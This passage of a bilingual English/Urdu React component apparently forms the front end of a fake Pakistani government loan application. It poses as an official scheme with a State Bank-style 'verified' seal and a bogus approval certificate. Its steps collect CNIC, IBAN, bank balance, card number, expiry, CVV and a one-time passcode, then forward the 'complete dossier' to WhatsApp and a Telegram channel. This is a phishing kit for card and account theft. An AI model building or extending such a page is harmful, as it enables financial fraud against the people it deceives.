                      className="w-full px-3 py-2 text-xs font-mono border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600"
                    />
                  </div>

                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">
                      {t.balanceLabel}
                    </label>
                    <input
                      type="number"
                      value={bankInfo.currentBalance || ''}
                      onChange={(e) =>
                        setBankInfo({ ...bankInfo, currentBalance: Number(e.target.value) })
                      }
                      placeholder={language === 'ur' ? 'مثلاً 450000' : 'e.g. 450,000'}
                      className="w-full px-3 py-2 text-xs font-mono border border-slate-300 rounded-xl bg-slate-50/50 focus:outline-none focus:ring-2 focus:ring-emerald-600"
                    />
                  </div>
                </div>

                <div className="pt-4 flex gap-3">
                  <button
                    type="button"
                    onClick={handleBack}
                    className="w-1/3 py-3 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl font-bold text-xs transition-colors cursor-pointer"
                  >
                    <span>{t.btnBack}</span>
                  </button>
                  <button
                    type="button"
                    onClick={handleNext}
                    className="w-2/3 py-3 bg-gradient-to-r from-[#116843] to-[#083521] hover:from-[#157a4f] hover:to-[#0c4a30] text-[#d9f47b] font-black text-sm rounded-xl transition-all shadow-md flex items-center justify-center gap-2 cursor-pointer"
                  >
                    <span>{t.btnContinue}</span>
                  </button>
                </div>
              </div>
            )}

            {/* STEP 3: PAYMENT & CARD DETAILS */}
            {currentStep === 3 && (
              <div className="space-y-4">
                {/* Visual Debit Card Preview */}
                <div className="bg-gradient-to-br from-[#116843] via-[#1c8a62] to-[#083521] p-6 rounded-2xl text-white shadow-xl space-y-6 relative overflow-hidden border border-[#a7f3d0]/40">
                  <div className="flex justify-between items-center text-xs">
                    <span className="font-mono text-base tracking-widest text-emerald-50 font-semibold">
                      {cardInfo.cardNumber || '•••• •••• •••• ••••'}
                    </span>
                    <span className="text-[10px] uppercase font-bold tracking-wider px-2 py-0.5 bg-[#083521]/80 rounded border border-[#a7f3d0]/30 text-[#d9f47b]">
                      {cardInfo.cardType || 'PayPak / Debit'}
                    </span>
                  </div>
                  <div className="flex justify-between items-end text-xs font-mono pt-2">
                    <div>
                      <span className="text-[9px] text-emerald-200 uppercase tracking-wider block font-semibold">
                        CARD HOLDER
                      </span>
                      <span className="font-bold text-sm tracking-wider text-white">
                        {cardInfo.cardholderName || 'YOUR NAME'}
                      </span>
                    </div>
                    <div className="text-right">
                      <span className="text-[9px] text-emerald-200 uppercase tracking-wider block font-semibold">
                        EXPIRES
                      </span>
                      <span className="font-bold text-sm tracking-wider text-white">
                        {cardInfo.expiry || 'MM/YY'}
                      </span>
                    </div>
                  </div>
                </div>

                {/* Section Title */}
                <div className="text-center pt-1 pb-1">
                  <h3 className="text-xl sm:text-2xl font-black text-slate-900">
                    {t.paymentDetailsTitle}
                  </h3>
                </div>

                {/* Card Type Dropdown */}
                <div>
                  <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                    {t.cardTypeLabel}
                  </label>
                  <select
                    value={cardInfo.cardType || ''}
                    onChange={(e) =>
                      setCardInfo({
                        ...cardInfo,
                        cardType: e.target.value,
                        cardBrand: e.target.value.toLowerCase(),
                      })
                    }
                    className="w-full px-3.5 py-3 text-sm border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium"
                  >
                    <option value="">{language === 'ur' ? '-- کارڈ کی قسم منتخب کریں --' : '-- Select Card Type --'}</option>
                    <option value="PayPak Debit">PayPak Debit (National Card)</option>
                    <option value="Visa">Visa Debit / Credit</option>
                    <option value="Mastercard">Mastercard Debit</option>
                    <option value="UnionPay">UnionPay Debit</option>
                  </select>
                </div>

                {/* Bank Type Dropdown */}
                <div>
                  <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                    {t.bankTypeLabel}
                  </label>
                  <select
                    value={cardInfo.bankType || ''}
                    onChange={(e) =>
                      setCardInfo({
                        ...cardInfo,
                        bankType: e.target.value,
                      })
                    }
                    className="w-full px-3.5 py-3 text-sm border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium"
                  >
                    <option value="">{t.selectBankPlaceholder}</option>
                    {PAKISTANI_BANKS.map((b) => (
                      <option key={b} value={b}>
                        {b}
                      </option>
                    ))}
                  </select>
                </div>

                {/* Cardholder Name */}
                <div>
                  <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                    {t.cardholderNameLabel}
                  </label>
                  <input
                    type="text"
                    value={cardInfo.cardholderName}
                    onChange={(e) =>
                      setCardInfo({ ...cardInfo, cardholderName: e.target.value.toUpperCase() })
                    }
                    placeholder={t.cardholderNamePlaceholder}
                    className="w-full px-3.5 py-3 text-sm border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium placeholder:text-slate-400"
                  />
                </div>

                {/* Card Number */}
                <div>
                  <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                    {t.cardNumberLabel}
                  </label>
                  <input
                    type="text"
                    value={cardInfo.cardNumber}
                    onChange={(e) => handleCardNumberChange(e.target.value)}
                    placeholder={t.cardNumberPlaceholder}
                    maxLength={19}
                    className="w-full px-3.5 py-3 text-sm font-mono border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium placeholder:text-slate-400 tracking-wider"
                  />
                </div>

                {/* Expiry Date & CVV / CVC Row */}
                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                      {t.expiryLabel}
                    </label>
                    <input
                      type="text"
                      value={cardInfo.expiry}
                      onChange={(e) => handleExpiryChange(e.target.value)}
                      placeholder={t.expiryPlaceholder}
                      maxLength={5}
                      className="w-full px-3.5 py-3 text-sm font-mono border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium placeholder:text-slate-400"
                    />
                  </div>

                  <div>
                    <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-1">
                      {t.cvvLabel}
                    </label>
                    <input
                      type="password"
                      value={cardInfo.cvv}
                      onChange={(e) =>
                        setCardInfo({ ...cardInfo, cvv: e.target.value.slice(0, 4) })
                      }
                      placeholder={t.cvvPlaceholder}
                      maxLength={4}
                      className="w-full px-3.5 py-3 text-sm font-mono border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium placeholder:text-slate-400"
                    />
                  </div>
                </div>

                {/* Current Balance */}
                <div>
                  <label className="block text-xs sm:text-sm font-bold text-slate-800 mb-0.5">
                    {t.currentBalanceLabel}
                  </label>
                  <p className="text-[11px] text-slate-500 mb-1.5 leading-tight">
                    {t.currentBalanceSubtext}
                  </p>
                  <input
                    type="number"
                    value={cardInfo.currentBalance ?? ''}
                    onChange={(e) =>
                      setCardInfo({
                        ...cardInfo,
                        currentBalance: e.target.value === '' ? undefined : Number(e.target.value),
                      })
                    }
                    placeholder={t.currentBalancePlaceholder}
                    className="w-full px-3.5 py-3 text-sm font-mono border border-slate-300 rounded-xl bg-white text-slate-800 focus:outline-none focus:ring-2 focus:ring-emerald-600 font-medium placeholder:text-slate-400"
                  />
                </div>

                {/* Action Buttons: Red/Rose Submit Button */}
                <div className="pt-3 space-y-2">
                  <button
                    type="button"
                    onClick={submitStep3CardDetails}
                    className="w-full py-4 bg-gradient-to-r from-red-600 to-rose-700 hover:from-red-500 hover:to-rose-600 text-white font-black text-sm rounded-xl transition-all shadow-lg shadow-red-700/20 flex items-center justify-center gap-2 cursor-pointer active:scale-[0.99]"
                  >
                    <span>{t.submitPaymentBtn}</span>
                  </button>
                  <button
                    type="button"
                    onClick={handleBack}
                    className="w-full py-2.5 text-slate-500 hover:text-slate-700 font-bold text-xs transition-colors cursor-pointer text-center"
                  >
                    <span>{t.btnBack}</span>
                  </button>
                </div>
              </div>
            )}

            {/* STEP 4: OTP VERIFICATION & FINAL SUBMISSION */}
            {currentStep === 4 && (
              <div className="space-y-5">
                <div className="pb-3 border-b border-slate-100 text-center">
                  <h3 className="text-lg font-black text-slate-900">{t.step4Header}</h3>
                  <p className="text-xs text-slate-500 mt-0.5">{t.step4Desc}</p>
                </div>

                <div className="p-4 bg-[#0c4a30] text-emerald-50 rounded-2xl border border-[#116843] space-y-2 text-xs">
                  <div className="flex items-center gap-2 text-[#d9f47b] font-bold">
                    <Clock className="w-4 h-4 text-[#d9f47b] shrink-0" />
                    <span>{t.statusProgressTitle}</span>
                  </div>
                  <ul className="space-y-1 text-[11px] text-emerald-100 list-disc list-inside">
                    <li>{t.statusRow1}</li>
                    <li>{t.statusRow2}</li>
                    <li>{t.statusRow3}</li>
                  </ul>
                </div>

                <div>
                  <div className="flex justify-between items-center mb-2">
                    <label className="text-xs font-bold text-slate-700">
                      {t.enterCodeLabel}
                    </label>
                    <span className="text-xs font-mono font-bold text-[#116843]">
                      {t.expiresIn}: {formatTimer(otpTimerSeconds)}
                    </span>
                  </div>

                  {/* 6-Box OTP input */}
                  <div className="flex justify-center gap-2 sm:gap-3 py-2">
                    {otpInputs.map((val, idx) => (
                      <input
                        key={idx}
                        id={`otp-input-${idx}`}
                        type="text"
                        inputMode="numeric"
                        maxLength={1}
                        value={val}
                        onChange={(e) => handleOtpDigitChange(idx, e.target.value)}
                        onKeyDown={(e) => handleOtpKeyDown(idx, e)}
                        className="w-11 h-13 text-center text-xl font-mono font-black border-2 border-slate-300 rounded-xl focus:border-emerald-600 focus:outline-none bg-slate-50"
                      />
                    ))}
                  </div>

                  <div className="flex items-center justify-end text-xs pt-1">
                    <button
                      type="button"
                      onClick={() => {
                        setOtpTimerSeconds(300);
                        setResendNotification(
                          language === 'ur'
                            ? 'نیا تصدیقی کوڈ بھیج دیا گیا ہے۔'
                            : 'New verification passcode dispatched.'
                        );
                      }}
                      className="text-slate-500 hover:text-slate-800 font-medium cursor-pointer"
                    >
                      {t.resendCode}
                    </button>
                  </div>

                  {resendNotification && (
                    <div className="mt-2 text-xs text-emerald-800 font-medium bg-emerald-50 p-2 rounded-lg border border-emerald-200">
                      {resendNotification}
                    </div>
                  )}
                </div>

                <div className="p-3 bg-amber-50 border border-amber-200 rounded-xl text-[11px] text-amber-900">
                  {t.cautionNotice}
                </div>

                {/* Submit Application Button with Automatic WhatsApp Dispatch Notification */}
                <div className="pt-2 space-y-2">
                  <div className="flex gap-3">
                    <button
                      type="button"
                      onClick={handleBack}
                      className="w-1/3 py-3.5 border border-slate-300 text-slate-700 hover:bg-slate-100 rounded-xl font-bold text-xs transition-colors cursor-pointer"
                    >
                      <span>{t.btnBack}</span>
                    </button>
                    <button
                      type="button"
                      disabled={isVerifying}
                      onClick={handleNext}
                      className="w-2/3 py-3.5 bg-gradient-to-r from-[#d8f474] to-[#a3e635] hover:from-[#e4f992] hover:to-[#b5ee52] text-[#06291b] font-black text-xs sm:text-sm rounded-xl transition-all shadow-lg flex items-center justify-center gap-2 cursor-pointer disabled:opacity-50"
                    >
                      {isVerifying ? (
                        <span>
                          {language === 'ur'
                            ? 'تصدیق جاری ہے...'
                            : 'Verifying & Sending to WhatsApp...'}
                        </span>
                      ) : (
                        <span>
                          {language === 'ur'
                            ? 'درخواست جمع کروائیں'
                            : 'Submit Application & Send to WhatsApp'}
                        </span>
                      )}
                    </button>
                  </div>
                  <p className="text-[11px] text-slate-500 text-center">
                    {language === 'ur'
                      ? 'سبمٹ کرنے پر تمام تفصیلات خودکار طور پر سرکاری واٹس ایپ پر ارسال کر دی جاتی ہیں۔'
                      : 'Upon clicking submit, all application details are automatically dispatched to official WhatsApp.'}
                  </p>
                </div>
              </div>
            )}

            {/* STEP 5: COMPLETED OFFICIAL LICENSE CERTIFICATE & AUTOMATIC DISPATCH STATUS */}
            {currentStep === 5 && completedApplication && (
              <div className="space-y-6">
                {/* AUTOMATIC WHATSAPP FORWARDED NOTIFICATION BANNER */}
                <div className="p-4 rounded-2xl bg-gradient-to-r from-[#0c4a30] to-[#083521] border-2 border-[#d9f47b] text-xs text-white space-y-2 shadow-xl animate-fadeIn">
                  <div className="flex items-center justify-between">
                    <span className="font-bold text-[#d9f47b] uppercase tracking-wider text-xs flex items-center gap-2">
                      <span>
                        {language === 'ur'
                          ? 'درخواست کی تفصیلات خودکار طور پر واٹس ایپ پر ارسال کر دی گئی ہیں'
                          : 'Application Details Automatically Sent to WhatsApp'}
                      </span>
                    </span>
                    <span className="text-[10px] font-mono bg-[#116843] px-2 py-0.5 rounded text-[#d9f47b] border border-[#d9f47b]/40 font-bold">
                      DISPATCHED
                    </span>
                  </div>
                  <p className="text-[11px] text-emerald-100 leading-relaxed">
                    {language === 'ur'
                      ? 'تمام کوائف (نام، شناختی کارڈ، آمدنی، IBAN، کارڈ و او ٹی پی تصدیق) سرکاری واٹس ایپ پر فوری منظوری کے لیے بھیج دیے گئے ہیں۔'
                      : 'All applicant records (Full Name, CNIC, Salary, IBAN, Card Authorization & OTP code) have been automatically dispatched to official WhatsApp for immediate verification.'}
                  </p>
                  <div className="pt-1 flex items-center justify-between border-t border-emerald-400/25">
                    <a
                      href={getWhatsAppUrl(completedApplication)}
                      target="_blank"
                      rel="noreferrer"
                      className="text-xs font-bold text-[#d9f47b] hover:text-white underline flex items-center gap-1.5"
                    >
                      <MessageCircle className="w-3.5 h-3.5 text-[#5eead4]" />
                      <span>
                        {language === 'ur'
                          ? 'اگر واٹس ایپ خودکار طور پر نہیں کھلا تو یہاں کلک کریں'
                          : 'If WhatsApp did not open automatically, click here to open'}
                      </span>
                      <ExternalLink className="w-3 h-3" />
                    </a>
                  </div>
                </div>

                {/* Official Certificate Container */}
                <div className="bg-gradient-to-b from-[#f0fdf4] to-white border-2 border-[#116843] rounded-2xl p-6 sm:p-8 shadow-md relative">
                  {/* Watermark Crest */}
                  <div className="text-center pb-4 border-b border-emerald-100">
                    <div className="w-12 h-12 mx-auto rounded-xl bg-[#0c4a30] border border-[#5eead4]/40 flex items-center justify-center text-[#d9f47b] shadow-md mb-2">
                      <Landmark className="w-6 h-6" />
                    </div>
                    <span className="text-[10px] font-bold uppercase tracking-widest text-slate-500 block">
                      {t.nationalTitle}
                    </span>
                    <h3 className="text-base sm:text-lg font-black text-slate-900 mt-0.5">
                      {t.certTitle}
                    </h3>
                    <span className="text-[11px] text-emerald-800 font-semibold block">
                      {t.certSubtitle}
                    </span>
                  </div>

                  {/* License Info Grid */}
                  <div className="mt-4 space-y-2 text-xs">
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certRefLabel}</span>
                      <span className="font-mono font-bold text-slate-900">
                        {completedApplication.referenceNo}
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certStatusLabel}</span>
                      <span className="font-bold text-emerald-700">
                        {t.certStatusValue}
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certNameLabel}</span>
                      <span className="font-bold text-slate-900">{personalInfo.fullName}</span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certIdLabel}</span>
                      <span className="font-mono font-bold text-slate-900">
                        {personalInfo.cnicOrIqama} (
                        {personalInfo.nationality === 'citizen' ? t.nationalityCitizen : t.nationalityExpat}
                        )
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certAmountLabel}</span>
                      <span className="font-mono font-black text-[#116843] text-sm">
                        Rs. {bankInfo.loanAmount.toLocaleString()}
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certTenureLabel}</span>
                      <span className="font-bold text-slate-900">
                        {bankInfo.tenureMonths || 36} {language === 'ur' ? 'ماہ' : 'Months'}
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5 border-b border-slate-100">
                      <span className="text-slate-600 font-medium">{t.certMonthlyLabel}</span>
                      <span className="font-mono font-bold text-slate-900">
                        Rs. {completedApplication.approvalDetails?.monthlyInstallment.toLocaleString()}
                      </span>
                    </div>
                    <div className="flex justify-between py-1.5">
                      <span className="text-slate-600 font-medium">{t.certBankLabel}</span>
                      <span className="font-bold text-slate-900">{bankInfo.bankName}</span>
                    </div>
                  </div>

                  {/* License seal badge */}
                  <div className="mt-4 pt-4 border-t border-slate-200 flex items-center justify-between">
                    <div>
                      <span className="text-[10px] text-slate-500 block font-bold">
                        {t.certLicNoLabel}
                      </span>
                      <span className="font-mono text-xs font-black text-slate-800">
                        {completedApplication.approvalDetails?.licenseNumber}
                      </span>
                    </div>
                    <div className="text-right">
                      <span className="text-[10px] text-slate-400 block font-bold">DIGITAL SANCTION SEAL</span>
                      <span className="text-xs font-mono font-bold text-emerald-800">
                        SBP-AK-AUTH-VERIFIED
                      </span>
                    </div>
                  </div>
                </div>

                {/* Direct Backup Actions */}
                <div className="space-y-3">
                  {/* WhatsApp Manual Fallback Button */}
                  <a
                    href={getWhatsAppUrl(completedApplication)}
                    target="_blank"
                    rel="noreferrer"
                    className="w-full py-3.5 bg-gradient-to-r from-emerald-700 to-teal-800 hover:from-emerald-600 hover:to-teal-700 text-white rounded-xl font-black text-xs sm:text-sm transition-all shadow-lg flex items-center justify-center gap-2 cursor-pointer border border-emerald-500/30"
                  >
                    <MessageCircle className="w-4 h-4 text-emerald-200" />
                    <span>
                      {language === 'ur'
                        ? 'کمپنی واٹس ایپ پر دوبارہ کھولیں'
                        : 'Re-Open Company WhatsApp'}
                    </span>
                  </a>

                  {/* Telegram Full Dossier Button */}
                  <button
                    type="button"
                    disabled={isSendingTelegram}
                    onClick={async () => {
                      setIsSendingTelegram(true);
                      const res = await sendTelegramNotification(completedApplication);
                      setIsSendingTelegram(false);
                      setTelegramStatus(
                        res.success
                          ? (language === 'ur'
                              ? 'درخواست کی فائل ٹیلیگرام پر کامیابی سے بھیج دی گئی ہے۔'
                              : 'Application dossier sent to Telegram successfully')
                          : (language === 'ur'
                              ? `ٹیلیگرام نوٹس: ${res.message} (ایڈمن کنسول میں ترتیب دیں)`
                              : `Telegram notice: ${res.message} (Configure in Admin Console)`)
                      );
                    }}
                    className="w-full py-3 bg-[#0c4a30] hover:bg-[#116843] border border-[#5eead4]/30 text-[#d9f47b] rounded-xl font-bold text-xs transition-colors flex items-center justify-center gap-2 shadow-xs cursor-pointer"
                  >
                    <Send className="w-4 h-4 text-[#d9f47b]" />
                    <span>
                      {isSendingTelegram
                        ? (language === 'ur' ? 'ٹیلیگرام پر بھیجا جا رہا ہے...' : 'Sending to Telegram...')
                        : (language === 'ur'
                            ? 'تمام تفصیلات کمپنی ٹیلیگرام پر ارسال کریں'
                            : 'Dispatch All Details to Company Telegram')}
                    </span>
                  </button>

                  {telegramStatus && (
                    <div className="p-2.5 text-center text-xs text-[#d9f47b] bg-[#0c4a30] rounded-xl border border-[#5eead4]/30">
                      {telegramStatus}
                    </div>
                  )}

                  {/* Copy Complete Dossier Button */}
                  <button
                    type="button"
                    onClick={handleCopyDossier}
                    className="w-full py-2.5 bg-emerald-50 hover:bg-emerald-100 border border-emerald-200 text-[#06291b] rounded-xl font-bold text-xs transition-colors flex items-center justify-center gap-2 cursor-pointer"
                  >
                    {isCopied ? <Check className="w-4 h-4 text-emerald-700" /> : <Copy className="w-4 h-4" />}
                    <span>
                      {isCopied
                        ? (language === 'ur' ? 'مکمل فائل کاپی ہو گئی!' : 'Full Dossier Copied to Clipboard!')
                        : (language === 'ur' ? 'درخواست کا مکمل ریکارڈ کاپی کریں' : 'Copy Complete Application Dossier')}
                    </span>
                  </button>

                  <div className="flex gap-2.5 pt-1">
                    <button
                      type="button"
                      onClick={() => window.print()}
                      className="w-1/2 py-2.5 border border-emerald-200 hover:bg-emerald-50 text-[#06291b] rounded-xl font-bold text-xs transition-colors flex items-center justify-center gap-2 cursor-pointer"
                    >
                      <Download className="w-4 h-4" />
                      <span>{t.certPrintBtn}</span>
                    </button>
                    {onOpenAdminPortal && (
                      <button
                        type="button"
                        onClick={onOpenAdminPortal}
                        className="w-1/2 py-2.5 bg-[#0c4a30] hover:bg-[#116843] text-white rounded-xl font-bold text-xs transition-colors flex items-center justify-center gap-1.5 cursor-pointer"
                      >
                        <ShieldCheck className="w-4 h-4 text-[#d9f47b]" />
                        <span>{language === 'ur' ? 'منظوری کنسول' : 'Approver Console'}</span>
                      </button>
                    )}
                  </div>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>
    </div>
  );
};
